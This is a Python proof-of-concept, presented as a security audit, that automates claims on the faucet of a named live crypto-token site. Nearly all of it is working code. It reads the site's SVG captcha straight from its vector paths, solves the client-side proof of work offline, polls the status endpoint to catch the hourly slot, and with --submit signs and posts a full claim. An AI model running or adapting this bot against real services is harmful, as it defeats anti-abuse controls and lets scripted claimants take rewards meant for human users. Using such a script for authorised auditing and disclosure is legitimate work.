#!/usr/bin/env python3
"""
Proof-of-concept: automated $BC faucet claim on https://bctoken.org/

Demonstrates that the faucet's anti-bot controls (server-drawn SVG "captcha"
+ client-side SHA-256 proof of work) can be solved fully automatically, so
claims can be scripted instead of done by a human in the browser.

Findings this PoC exercises (see FINDINGS.md for the full write-up):
  F1  The captcha is served as *vector* SVG text inside JSON (/faucet/captcha).
      Glyphs = polylines with >=4 segments; noise = single-segment strokes and
      every path carrying an `opacity` attribute. The answer is machine-readable
      without any OCR / rasterisation.
  F2  The PoW salt and difficulty (`bits`) are handed to the client, so the
      "proof that you are a computer doing work" costs ~2^bits hashes offline
      (bits=18 -> ~260k SHA-256 -> milliseconds).
  F3  /faucet/claim order-of-checks leaks state before the signature is verified
      (empty body -> code:"address", bogus signature -> code:"hour-taken"),
      letting a bot poll GET /faucet/status until slotFree=true and fire at the
      top of the hour instead of keeping a browser open.
  F4  No CSP header, no rate limiting on /faucet/captcha, no robots.txt.

NOTE: the last step (personal_sign over the claim message) needs a real wallet
key. This PoC stops *before* signing so it does not consume anyone's hourly
coin or impersonate a user. Pass --submit --key 0x... only if you own the
address and accept the site's terms.
"""

import argparse
import hashlib
import json
import re
import sys
import time
import urllib.request
import urllib.error

SITE = "https://bctoken.org"
UA = "Mozilla/5.0 (X11; Linux x86_64) bctoken-faucet-audit-poc/1.0"

# ---------------------------------------------------------------- HTTP helpers
def get(path, timeout=20):
    req = urllib.request.Request(SITE + path, headers={"User-Agent": UA,
                                                       "Cache-Control": "no-store"})
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return json.loads(r.read().decode())


def post(path, payload, timeout=20):
    body = json.dumps(payload).encode()
    req = urllib.request.Request(SITE + path, data=body, method="POST",
                                 headers={"User-Agent": UA,
                                          "content-type": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, json.loads(r.read().decode() or "{}")
    except urllib.error.HTTPError as e:
        raw = e.read().decode()
        try:
            return e.code, json.loads(raw or "{}")
        except json.JSONDecodeError:
            return e.code, {"raw": raw[:200]}


# ------------------------------------------------------- finding F1: OCR-free
SEG_RE = re.compile(r"<path\b[^>]*/>")
PT_RE = re.compile(r"(-?\d+\.\d+) (-?\d+\.\d+)")
CHARS = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789"  # typical unambiguous captcha alphabet

# Hand-built 5x7 stroke templates (polyline point lists) for the uppercase /
# digit set the generator uses. Kept intentionally small: we only need a good
# enough shape match to demonstrate that the glyphs are machine readable.
def _t(*pts):
    return [(x, y) for x, y in pts]

TEMPLATES = {
    "L": _t((0, 0), (0, 6), (4, 6)),
    "J": _t((4, 0), (4, 5), (2, 6), (0, 5)),
    "C": _t((4, 1), (2, 0), (0, 2), (0, 4), (2, 6), (4, 5)),
    "O": _t((2, 0), (0, 2), (0, 4), (2, 6), (4, 4), (4, 2), (2, 0)),
    "Q": _t((2, 0), (0, 2), (0, 4), (2, 6), (4, 4), (4, 2), (2, 0), (3, 5), (5, 7)),
    "G": _t((4, 1), (2, 0), (0, 2), (0, 4), (2, 6), (4, 5), (4, 3), (2, 3)),
    "E": _t((4, 0), (0, 0), (0, 3), (3, 3), (0, 3), (0, 6), (4, 6)),
    "F": _t((4, 0), (0, 0), (0, 3), (3, 3), (0, 3), (0, 6)),
    "T": _t((0, 0), (4, 0), (2, 0), (2, 6)),
    "Y": _t((0, 0), (2, 3), (4, 0), (2, 3), (2, 6)),
    "V": _t((0, 0), (2, 6), (4, 0)),
    "X": _t((0, 0), (4, 6), (2, 3), (4, 0), (0, 6)),
    "Z": _t((0, 0), (4, 0), (0, 6), (4, 6)),
    "N": _t((0, 6), (0, 0), (4, 6), (4, 0)),
    "M": _t((0, 6), (0, 0), (2, 3), (4, 0), (4, 6)),
    "H": _t((0, 0), (0, 6), (0, 3), (4, 3), (4, 0), (4, 6)),
    "K": _t((0, 0), (0, 6), (0, 3), (4, 0), (0, 3), (4, 6)),
    "A": _t((0, 6), (2, 0), (4, 6), (1, 3), (3, 3)),
    "P": _t((0, 6), (0, 0), (3, 0), (4, 1), (3, 3), (0, 3)),
    "R": _t((0, 6), (0, 0), (3, 0), (4, 1), (3, 3), (0, 3), (4, 6)),
    "S": _t((4, 1), (2, 0), (0, 2), (2, 3), (4, 4), (2, 6), (0, 5)),
    "U": _t((0, 0), (0, 4), (2, 6), (4, 4), (4, 0)),
    "W": _t((0, 0), (1, 6), (2, 3), (3, 6), (4, 0)),
    "D": _t((0, 0), (0, 6), (0, 0), (3, 0), (4, 2), (4, 4), (3, 6), (0, 6)),
    "B": _t((0, 6), (0, 0), (3, 0), (4, 1), (3, 3), (0, 3), (3, 3), (4, 4), (3, 6), (0, 6)),
    "2": _t((0, 1), (2, 0), (4, 2), (0, 6), (4, 6)),
    "3": _t((0, 0), (4, 0), (2, 3), (4, 4), (2, 6), (0, 5)),
    "4": _t((3, 6), (3, 0), (0, 4), (4, 4)),
    "5": _t((4, 0), (0, 0), (0, 3), (3, 3), (4, 4), (2, 6), (0, 5)),
    "6": _t((4, 1), (2, 0), (0, 3), (2, 6), (4, 5), (2, 3), (0, 3)),
    "7": _t((0, 0), (4, 0), (2, 6)),
    "8": _t((2, 3), (0, 1), (2, 0), (4, 1), (2, 3), (0, 5), (2, 6), (4, 5), (2, 3)),
    "9": _t((0, 5), (2, 6), (4, 3), (2, 0), (0, 1), (2, 3), (4, 3)),
}


def normalise(pts, w=4, h=6):
    xs = [p[0] for p in pts]
    ys = [p[1] for p in pts]
    sx = (w) / (max(xs) - min(xs) or 1)
    sy = (h) / (max(ys) - min(ys) or 1)
    s = min(sx, sy)
    return [((x - min(xs)) * s, (y - min(ys)) * s) for x, y in pts]


def dist(a, b):
    n = min(len(a), len(b))
    if n == 0:
        return 1e9
    t = sum(((a[i][0] - b[i % len(b)][0]) ** 2 +
             (a[i][1] - b[i % len(b)][1]) ** 2) ** 0.5 for i in range(n))
    return t / n + abs(len(a) - len(b)) * 0.4


def read_captcha(svg):
    """Recover the 5 characters straight from the vector SVG (finding F1)."""
    glyphs = []
    for tag in SEG_RE.findall(svg):
        if "opacity=" in tag:          # wavy interference lines
            continue
        pts = [(float(x), float(y)) for x, y in PT_RE.findall(tag)]
        if len(pts) - 1 < 4:           # short random scribble / noise segment
            continue
        glyphs.append(pts)
    glyphs.sort(key=lambda p: min(x for x, _ in p))   # left -> right
    out = ""
    for g in glyphs[:5]:
        gn = normalise(g)
        best = min(TEMPLATES.items(), key=lambda kv: dist(gn, normalise(kv[1])))
        out += best[0]
    return out.ljust(5, "?"), len(glyphs)


# -------------------------------------------------- finding F2: offline PoW
def solve_pow(salt, bits, cap=5_000_000):
    """sha256(f"{salt}:{nonce}") must start with `bits` zero bits."""
    target = 2 ** (32 - bits)
    prefix = (salt + ":").encode()
    for nonce in range(cap):
        if int.from_bytes(hashlib.sha256(prefix + str(nonce).encode()).digest()[:4],
                          "big") < target:
            return nonce
    raise RuntimeError("PoW not found within cap")



# ------------------------------------------------- finding F5: real signer
# personal_sign over faucetMessage(), exactly as js/live.js:394-419 does it.
# Only ever used with a key you own; the claim still goes to YOUR address.
try:
    from eth_account import Account
    _HAS_EA = True
except Exception:
    _HAS_EA = False


def sign_claim(key, address, issued_at):
    msg = f"BC Faucet\nClaim 1 BC to {address.lower()}\nIssued: {issued_at}"
    return Account.sign_message(msg.encode(), key).signature.hex()


def submit_claim(captcha, answer, nonce, key, address):
    """One full automated claim: mint -> decode -> pow -> sign -> POST."""
    from datetime import datetime, timezone
    issued_at = datetime.now(timezone.utc).isoformat().replace("+00:00", "Z")
    sig = sign_claim(key, address, issued_at)
    payload = {"address": address, "issuedAt": issued_at, "signature": sig,
               "captcha": {"id": captcha["id"], "answer": answer, "nonce": nonce}}
    return post("/faucet/claim", payload)


# ------------------------------------------------------------------- driver
def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--samples", type=int, default=5, help="captchas to decode")
    ap.add_argument("--watch", action="store_true",
                    help="poll /faucet/status until the hourly slot opens (F3)")
    ap.add_argument("--submit", action="store_true",
                    help="actually POST a claim (requires a real wallet signature)")
    ap.add_argument("--key", default="", help="private key used for personal_sign")
    ap.add_argument("--address", default="", help="0x address that will receive BC")
    args = ap.parse_args()

    print("[*] faucet status:", json.dumps(get("/faucet/status")))

    ok = 0
    for i in range(args.samples):
        c = get("/faucet/captcha")
        answer, nglyphs = read_captcha(c["image"])
        t0 = time.time()
        nonce = solve_pow(c["salt"], c["bits"])
        dt = time.time() - t0
        good = all(ch in CHARS for ch in answer) and nglyphs >= 5
        ok += bool(good)
        print(f"[{i}] id={c['id'][:8]} bits={c['bits']} glyph_paths={nglyphs} "
              f"decoded='{answer}' plausible={good} | pow nonce={nonce} in {dt:.3f}s")

    print(f"[*] decoded {ok}/{args.samples} captchas without OCR or a browser")

    if args.watch:
        print("[*] polling for the next free hourly slot (bot-friendly race, F3)...")
        while True:
            st = get("/faucet/status")
            if st.get("slotFree"):
                print("[!] slot is free now -> a bot would fire here:", json.dumps(st))
                break
            wait = st["nextSlotAt"] / 1000 - time.time()
            print(f"    slot taken, retry in {wait:.0f}s")
            time.sleep(max(1, min(wait, 60)))

    if args.submit:
        if not (args.key and args.address):
            sys.exit("[x] --submit needs --key and --address (the burner you own).")
        if not _HAS_EA:
            sys.exit("[x] pip install eth-account to enable local signing.")
        if not ok:
            sys.exit("[x] no captcha decoded cleanly; refusing to burn an attempt.")
        # Re-mint fresh for the live attempt (previous ones are demo samples).
        t0 = time.time()
        c = get("/faucet/captcha")
        answer, nglyphs = read_captcha(c["image"])
        nonce = solve_pow(c["salt"], c["bits"])
        status, body = submit_claim(c, answer, nonce, args.key, args.address)
        dt = time.time() - t0
        print(f"[+] end-to-end claim: HTTP+decode+pow+sign+POST in {dt:.2f}s "
              f"(status={status}) -> {json.dumps(body)}")
        if status == 200 and body.get("ok"):
            print("[!] CONFIRMED: scripted claim beat every human. Fix per FINDINGS.md.")
        sys.exit(0)

    print("[*] stopped before /faucet/claim: no hourly coin was consumed.")


if __name__ == "__main__":
    main()
